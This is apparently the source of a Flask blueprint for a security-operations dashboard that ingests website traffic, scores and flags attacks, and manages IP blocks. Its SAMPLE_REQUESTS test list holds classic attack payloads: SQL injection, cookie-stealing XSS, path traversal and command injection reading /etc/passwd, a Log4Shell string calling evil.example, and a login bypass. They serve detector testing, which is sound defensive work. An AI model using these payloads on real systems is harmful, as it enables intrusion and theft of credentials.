"""Flask blueprint: website-traffic ingest, SOC dashboard API, response actions, pages."""
from __future__ import annotations

import base64
import hmac
import json
import time
from typing import Any

from flask import Blueprint, Response, jsonify, render_template, request

from src.config import settings
from src.web import response as resp
from src.web import storage_web as sw
from src.web.detector import PLAYBOOKS, get_detector, load_metadata
from src.web.intel import get_intel
from src.web.http_event import HttpEvent, from_dict, parse_log_line
from src.web.pipeline import get_pipeline

bp = Blueprint("web", __name__)
MAX_BATCH = 1000
MAX_MIRROR_BODY = 64 * 1024
_SITE_CACHE: dict[str, tuple[float, dict[str, Any] | None]] = {}

SAMPLE_REQUESTS = [
    {"method": "GET", "url": "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", "client_ip": "203.0.113.50", "label": "SQL injection (UNION)"},
    {"method": "GET", "url": "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", "client_ip": "203.0.113.51", "label": "Reflected XSS"},
    {"method": "GET", "url": "/download?file=../../../../etc/passwd", "client_ip": "203.0.113.52", "label": "Path traversal"},
    {"method": "GET", "url": "/ping?host=8.8.8.8;cat%20/etc/passwd", "client_ip": "203.0.113.53", "label": "Command injection"},
    {"method": "GET", "url": "/", "client_ip": "203.0.113.54", "headers": {"user-agent": "${jndi:ldap://evil.example/a}"}, "label": "Log4Shell"},
    {"method": "GET", "url": "/.env", "client_ip": "203.0.113.55", "headers": {"user-agent": "sqlmap/1.7"}, "label": "Scanner + sensitive file"},
    {"method": "POST", "url": "/login", "client_ip": "198.51.100.7", "headers": {"content-type": "application/x-www-form-urlencoded"}, "body": "username=admin%27%20OR%20%271%27%3D%271&password=x", "label": "Login bypass"},
    {"method": "GET", "url": "/products?id=42&color=red", "client_ip": "198.51.100.20", "label": "Normal request (should stay clean)"},
    {"method": "POST", "url": "/contact", "client_ip": "198.51.100.21", "headers": {"content-type": "application/x-www-form-urlencoded"}, "body": "name=Patrick+O%27Brien&message=Looking+for+the+union+station+schedule", "label": "Hard negative: apostrophe + 'union' (should stay clean)"},
]


# ------------------------------------------------------------------ helpers ---
def _api_key() -> str | None:
    """Read site API key strictly from HTTP headers (query-param keys are rejected)."""
    api_key = (request.headers.get("X-Api-Key") or "").strip()
    if api_key:
        return api_key
    auth = request.headers.get("Authorization", "")
    if auth.lower().startswith("bearer "):
        token = auth[7:].strip()
        if token:
            return token
    return None


def _site() -> dict[str, Any] | None:
    key = _api_key()
    if not key:
        return None
    hit = _SITE_CACHE.get(key)
    if hit and time.time() - hit[0] < 30:
        return hit[1]
    site = sw.site_for_key(key)
    if len(_SITE_CACHE) > 1000:
        _SITE_CACHE.clear()
    _SITE_CACHE[key] = (time.time(), site)
    return site


def _need_key():
    site = _site()
    if not site:
        return None, (jsonify({"success": False, "error": "Missing or invalid API key (use X-Api-Key or Authorization: Bearer header)."}), 401)
    return site, None


def _csrf_guard():
    """No login by default, so mutating dashboard calls must be same-origin JSON with a custom header
    (a header a cross-site form/image cannot set; browsers block it without a CORS preflight we never grant)."""
    if request.headers.get("X-Requested-With") != "soc-dashboard":
        return jsonify({"success": False, "error": "Missing X-Requested-With header."}), 403
    return None


def _ok(**kw):
    return jsonify({"success": True, **kw})


def _err(msg: str, code: int = 400):
    return jsonify({"success": False, "error": msg}), code


def _base_url() -> str:
    return request.host_url.rstrip("/")


@bp.before_app_request
def optional_password_gate():
    """Fail-closed HTTP Basic auth gate: requires DASHBOARD_PASSWORD unless DEV_ALLOW_NO_AUTH=true
    is explicitly set for local development. Key-authenticated machine endpoints (ingest, mirror,
    blocklist) and static assets are exempt."""
    p = request.path
    if p.startswith(("/mirror", "/api/v1/ingest", "/api/v1/blocklist", "/static/")):
        return None
    from flask import current_app
    expected_pw = current_app.config.get("DASHBOARD_PASSWORD", settings.dashboard_password)
    allow_no_auth = bool(current_app.config.get("DEV_ALLOW_NO_AUTH", settings.dev_allow_no_auth))
    if not expected_pw:
        if allow_no_auth:
            return None
        return Response(
            "Dashboard authentication is required. Set DASHBOARD_PASSWORD or explicitly set DEV_ALLOW_NO_AUTH=true for local development.",
            503,
            mimetype="text/plain",
        )
    hdr = request.headers.get("Authorization", "")
    if hdr.startswith("Basic "):
        try:
            _, _, pw = base64.b64decode(hdr[6:]).decode("utf-8").partition(":")
            if hmac.compare_digest(pw, expected_pw):
                return None
        except Exception:  # noqa: BLE001
            pass
    return Response("Authentication required", 401, {"WWW-Authenticate": 'Basic realm="AI threat detect"'})


# -------------------------------------------------------------------- ingest ---
@bp.route("/api/v1/ingest", methods=["POST"])
def ingest():
    site, bad = _need_key()
    if bad:
        return bad
    raw = request.get_data(cache=False)
    try:
        if request.mimetype == "application/x-ndjson" or (raw[:1] != b"[" and b"\n{" in raw[:4096] and raw.lstrip()[:1] == b"{" and not raw.lstrip().startswith(b'{"events"')):
            items = [json.loads(ln) for ln in raw.decode("utf-8", "replace").splitlines() if ln.strip()]
        else:
            data = json.loads(raw or b"null")
            items = data.get("events", [data]) if isinstance(data, dict) else data
    except ValueError:
        return _err("Body must be JSON: one event, a list, {\"events\": [...]}, or NDJSON.")
    if not isinstance(items, list) or not items:
        return _err("No events supplied.")
    if len(items) > MAX_BATCH:
        return _err(f"Max {MAX_BATCH} events per call.", 413)
    events = [from_dict(i, source="api") for i in items if isinstance(i, dict)]
    ok, dropped = get_pipeline().submit(site, events)
    return jsonify({"success": True, "accepted": ok, "dropped": dropped}), 202 if not dropped else 503


@bp.route("/api/v1/ingest/logs", methods=["POST"])
def ingest_logs():
    site, bad = _need_key()
    if bad:
        return bad
    lines = request.get_data(cache=False).decode("utf-8", "replace").splitlines()[:MAX_BATCH * 5]
    events = [e for e in (parse_log_line(ln, source="log") for ln in lines) if e]
    ok, dropped = get_pipeline().submit(site, events)
    return jsonify({"success": True, "accepted": ok, "dropped": dropped, "unparsed": len(lines) - len(events)}), 202


@bp.route("/mirror", defaults={"sub": ""}, methods=["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS", "TRACE"])
@bp.route("/mirror/<path:sub>", methods=["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS", "TRACE"])
def mirror(sub: str):
    """nginx `mirror` target: the *same* request the site received arrives here. Always answers 204 fast."""
    site = _site()
    if not site:
        return Response(status=401)
    h = request.headers
    target = h.get("X-Original-URI") or ("/" + sub + ("?" + request.query_string.decode("latin-1") if request.query_string else ""))
    headers = {k.lower(): v for k, v in h.items() if k.lower() not in {"x-api-key", "x-original-uri", "x-original-host", "x-original-method",
                                                                      "host", "content-length", "connection", "x-real-ip"}}
    if h.get("X-Original-Host"):
        headers["host"] = h["X-Original-Host"]
    body = request.stream.read(MAX_MIRROR_BODY) if request.method in ("POST", "PUT", "PATCH", "DELETE") else b""
    ev = from_dict({"method": h.get("X-Original-Method") or request.method, "url": target, "headers": headers,
                    "body": body.decode("latin-1"), "client_ip": h.get("X-Real-IP") or request.remote_addr}, source="mirror")
    get_pipeline().submit(site, [ev])
    return Response(status=204)


# --------------------------------------------------------------- dashboard API ---
def _site_arg() -> int | None:
    v = request.args.get("site")
    return int(v) if v and v.isdigit() else None


def _since_arg() -> float | None:
    try:
        v = float(request.args.get("since_ts", 0) or 0)
    except ValueError:
        return None
    return v if v > 0 else None


@bp.route("/api/v1/web/map/world.json")
def world_map():
    f = settings.data_dir / "map" / "world.json"
    if not f.exists():
        return _err("Map data not fetched yet (run: python -m src.deploy).", 404)
    return Response(f.read_bytes(), mimetype="application/json", headers={"Cache-Control": "public, max-age=86400"})


@bp.route("/api/v1/web/health")
def health():
    return _ok(pipeline=get_pipeline().stats(), model=load_metadata(), detector_ready=get_detector().ready)


@bp.route("/api/v1/web/overview")
def overview():
    minutes = min(max(int(request.args.get("minutes", 60)), 5), 1440)
    data = sw.overview(_site_arg(), minutes, _since_arg())
    cn = get_intel().countries
    return _ok(**data, country_names={o["country"]: cn.get(o["country"], {}) for o in data["origins"]}, pipeline=get_pipeline().stats())


@bp.route("/api/v1/web/events")
def events():
    a = request.args
    rows = sw.list_events(_site_arg(), since_id=int(a.get("since_id", 0) or 0), min_severity=a.get("min_severity"),
                          category=a.get("category") or None, threats_only=a.get("threats_only") == "1",
                          status=a.get("status") or None, ip=a.get("ip") or None, q=(a.get("q") or "")[:100] or None,
                          limit=int(a.get("limit", 100)), before_id=int(a.get("before_id", 0) or 0) or None,
                          verdict=a.get("verdict") or None, since_ts=_since_arg(), kind=a.get("kind") or None)
    return _ok(events=rows)


@bp.route("/api/v1/web/events/hidden")
def events_hidden():
    """How much a screen 'Clear' is currently hiding (the data itself is never deleted)."""
    try:
        ts = float(request.args.get("before_ts", 0))
    except ValueError:
        return _err("before_ts must be a number.")
    return _ok(**sw.count_before(ts, _site_arg()))


@bp.route("/api/v1/web/events/<int:eid>/mark", methods=["POST"])
def event_mark(eid: int):
    """Analyst verdict: attack (a miss if the AI let it through) / benign / clear."""
    if (g := _csrf_guard()):
        return g
    d = request.get_json(silent=True) or {}
    try:
        r = sw.mark_event(eid, str(d.get("verdict", "")))
    except ValueError as exc:
        return _err(str(exc))
    if r is None:
        return _err("Event not found.", 404)
    return _ok(**r, stats=sw.ai_stats())


@bp.route("/api/v1/web/ai-stats")
def ai_stats():
    return _ok(stats=sw.ai_stats(_site_arg()))


@bp.route("/api/v1/web/activity")
def activity():
    return _ok(activity=sw.list_activity(int(request.args.get("limit", 12) or 12)))


@bp.route("/api/v1/web/events/<int:eid>", methods=["GET", "PATCH"])
def event(eid: int):
    if request.method == "PATCH":
        if (g := _csrf_guard()):
            return g
        d = request.get_json(silent=True) or {}
        try:
            if not sw.update_event(eid, d.get("status"), d.get("note"), d.get("feedback")):
                return _err("Event not found.", 404)
        except ValueError as exc:
            return _err(str(exc))
        return _ok()
    ev = sw.get_event(eid)
    if not ev:
        return _err("Event not found.", 404)
    ev["intel"] = get_intel().lookup(ev.get("client_ip"))
    ev["playbook"] = (ev.get("request") or {}).get("playbook") or PLAYBOOKS.get(ev["category"], [])
    return _ok(event=ev)


@bp.route("/api/v1/web/attackers")
def attackers():
    rows = sw.attackers(_site_arg(), hours=min(int(request.args.get("hours", 24)), 720))
    intel = get_intel()
    for r in rows:
        i = intel.lookup(r["ip"])
        r.update(country=i["country"], country_name=i["country_name"], reputation=i["reputation"], rep_reasons=i["reasons"])
    return _ok(attackers=rows)


@bp.route("/api/v1/web/incidents")
def incidents():
    return _ok(incidents=sw.list_incidents(_site_arg(), request.args.get("status") or None))


@bp.route("/api/v1/web/incidents/<int:iid>", methods=["GET", "PATCH"])
def incident(iid: int):
    if request.method == "PATCH":
        if (g := _csrf_guard()):
            return g
        d = request.get_json(silent=True) or {}
        try:
            if not sw.update_incident(iid, d.get("status"), d.get("note")):
                return _err("Incident not found.", 404)
            if d.get("status"):
                sw.log_activity("incident", f"Incident #{iid} set to {str(d['status']).replace('_', ' ')}", None, iid)
        except ValueError as exc:
            return _err(str(exc))
        return _ok()
    inc = sw.get_incident(iid)
    if not inc:
        return _err("Incident not found.", 404)
    inc["intel"] = get_intel().lookup(inc["client_ip"])
    seen, steps = set(), []
    for cat in inc["categories"]:
        for line in PLAYBOOKS.get(cat, [])[:2]:
            if line not in seen:
                seen.add(line); steps.append(line)
    inc["playbook"] = steps[:8]
    return _ok(incident=inc)


@bp.route("/api/v1/web/report.pdf")
def report_pdf():
    from flask import Response
    from src.web.report import build_pdf
    try:
        hours = int(request.args.get("hours", 24))
    except ValueError:
        return _err("hours must be a number.")
    pdf, name = build_pdf(_site_arg(), hours)
    return Response(pdf, mimetype="application/pdf", headers={"Content-Disposition": f'attachment; filename="{name}"', "Cache-Control": "no-store"})


@bp.route("/api/v1/web/notify")
def notify_status():
    from src.web.notify import get_notifier
    return _ok(notify=get_notifier().stats())


@bp.route("/api/v1/web/notify/test", methods=["POST"])
def notify_test():
    blocked = _csrf_guard()
    if blocked:
        return blocked
    from src.web.notify import channels, get_notifier
    if not any(channels().values()):
        return _err("No notification channel is configured. Set one in .env (see docs/INTEGRATION.md) and restart.")
    return _ok(results=get_notifier().send_test())


@bp.route("/api/v1/web/ip/<path:ip>")
def ip_info(ip: str):
    """Geo + reputation for one IP (offline data; AbuseIPDB added when ABUSEIPDB_KEY is set)."""
    import ipaddress
    try:
        ipaddress.ip_address(ip)
    except ValueError:
        return _err("Not a valid IP address.")
    info = get_intel().lookup(ip)
    if request.args.get("deep") and get_intel().abuseipdb_enabled:
        info["abuseipdb"] = get_intel().abuseipdb(ip)
    return _ok(intel=info, abuseipdb_enabled=get_intel().abuseipdb_enabled, has_geo=get_intel().has_geo)


@bp.route("/api/v1/web/block", methods=["POST"])
def block():
    if (g := _csrf_guard()):
        return g
    d = request.get_json(silent=True) or {}
    try:
        hours = d.get("hours")
        r = sw.add_block(str(d.get("ip", "")), str(d.get("reason") or "Blocked by SOC analyst"), d.get("site_id"),
                         int(hours) if hours else None)
    except sw.BlockError as exc:
        return _err(str(exc))
    sw.bulk_update_ip(r["ip"], "investigating")
    sw.log_activity("block", f"Blocked {r['ip']}: {str(d.get('reason') or 'analyst action')[:80]}", d.get("site_id"))
    return _ok(block=r)


@bp.route("/api/v1/web/block/<path:ip>", methods=["DELETE"])
def unblock(ip: str):
    if (g := _csrf_guard()):
        return g
    n = sw.remove_block(ip)
    sw.log_activity("unblock", f"Unblocked {ip}")
    return _ok(removed=n)


@bp.route("/api/v1/web/blocklist")
def blocklist_json():
    blocks = sw.list_blocks(_site_arg())
    return _ok(blocks=blocks, rules=resp.render_block_rules(b["ip"] for b in blocks))


@bp.route("/api/v1/blocklist.txt")
@bp.route("/api/v1/blocklist.nginx", defaults={"fmt": "nginx"})
@bp.route("/api/v1/blocklist.apache", defaults={"fmt": "apache"})
def blocklist_feed(fmt: str = "plain"):
    """Machine feed for the site operator's cron job (authenticated with the site key)."""
    site, bad = _need_key()
    if bad:
        return bad
    ips = [b["ip"] for b in sw.list_blocks(site["id"])]
    return Response(resp.render_block_rules(ips)[fmt], mimetype="text/plain")


@bp.route("/api/v1/web/rules")
def rules_for_ip():
    ips = [i for i in request.args.get("ips", "").split(",") if i][:200]
    return _ok(rules=resp.render_block_rules(ips))


@bp.route("/api/v1/web/sites", methods=["GET", "POST"])
def sites():
    if request.method == "POST":
        if (g := _csrf_guard()):
            return g
        d = request.get_json(silent=True) or {}
        name, domain = str(d.get("name") or "").strip(), str(d.get("domain") or "").strip()
        if not name or not domain:
            return _err("name and domain are required.")
        site, key = sw.create_site(name, domain)
        sw.log_activity("site", f"Connected site {name} ({domain})", site["id"])
        return _ok(site=site, api_key=key, note="Copy this key now: it is shown once and only its hash is stored.")
    return _ok(sites=sw.list_sites())


@bp.route("/api/v1/web/sites/<int:sid>", methods=["DELETE"])
def site_delete(sid: int):
    if (g := _csrf_guard()):
        return g
    sw.delete_site(sid)
    _SITE_CACHE.clear()
    return _ok()


@bp.route("/api/v1/web/integration")
def integration():
    domain = request.args.get("domain", "xyz.com")
    return _ok(nginx=resp.nginx_mirror_config(_base_url(), domain), apache=resp.apache_config(_base_url()), base_url=_base_url())


@bp.route("/api/v1/web/analyze", methods=["POST"])
def analyze():
    """Score one request without storing it (analyst 'what does the model think of this?')."""
    if (g := _csrf_guard()):
        return g
    d = request.get_json(silent=True)
    if not isinstance(d, dict):
        return _err("JSON object expected.")
    v = get_detector().analyze_one(from_dict(d))
    return _ok(verdict=v.as_dict(), playbook=PLAYBOOKS.get(v.category, []))


@bp.route("/api/v1/web/test-attack", methods=["POST"])
def test_attack():
    """Push a handful of known-bad (and known-good) requests through the real pipeline for end-to-end verification."""
    if (g := _csrf_guard()):
        return g
    sid = (request.get_json(silent=True) or {}).get("site_id")
    site = next((s for s in sw.list_sites() if s["id"] == sid and s["active"]), None)
    if not site:
        return _err("Unknown site.", 404)
    events = []
    for s in SAMPLE_REQUESTS:
        e = from_dict({**s, "host": site["domain"]}, source="test")
        events.append(e)
    rows = get_pipeline().process_sync(site, events)
    return _ok(submitted=len(events), stored=len(rows))


# ---------------------------------------------------------------------- pages ---
@bp.route("/")
@bp.route("/traffic")
def traffic_page():
    return render_template("traffic.html", active_page="traffic", sites=sw.list_sites(), categories=sorted(PLAYBOOKS))


@bp.route("/requests")
def requests_page():
    return render_template("requests.html", active_page="requests", sites=sw.list_sites(), categories=sorted(PLAYBOOKS))


@bp.route("/help")
def help_page():
    return render_template("help.html", active_page="help", sites=sw.list_sites(), base_url=_base_url())


@bp.route("/incidents")
def incidents_page():
    return render_template("incidents.html", active_page="incidents", sites=sw.list_sites())


@bp.route("/attackers")
def attackers_page():
    return render_template("attackers.html", active_page="attackers", sites=sw.list_sites())


@bp.route("/sites")
def sites_page():
    return render_template("sites.html", active_page="sites", sites=sw.list_sites(), meta=load_metadata(), base_url=_base_url())


def register(app) -> None:
    app.register_blueprint(bp)
    sw.init_web_db()
    sw.purge(settings.retention_days)
    get_pipeline().start()
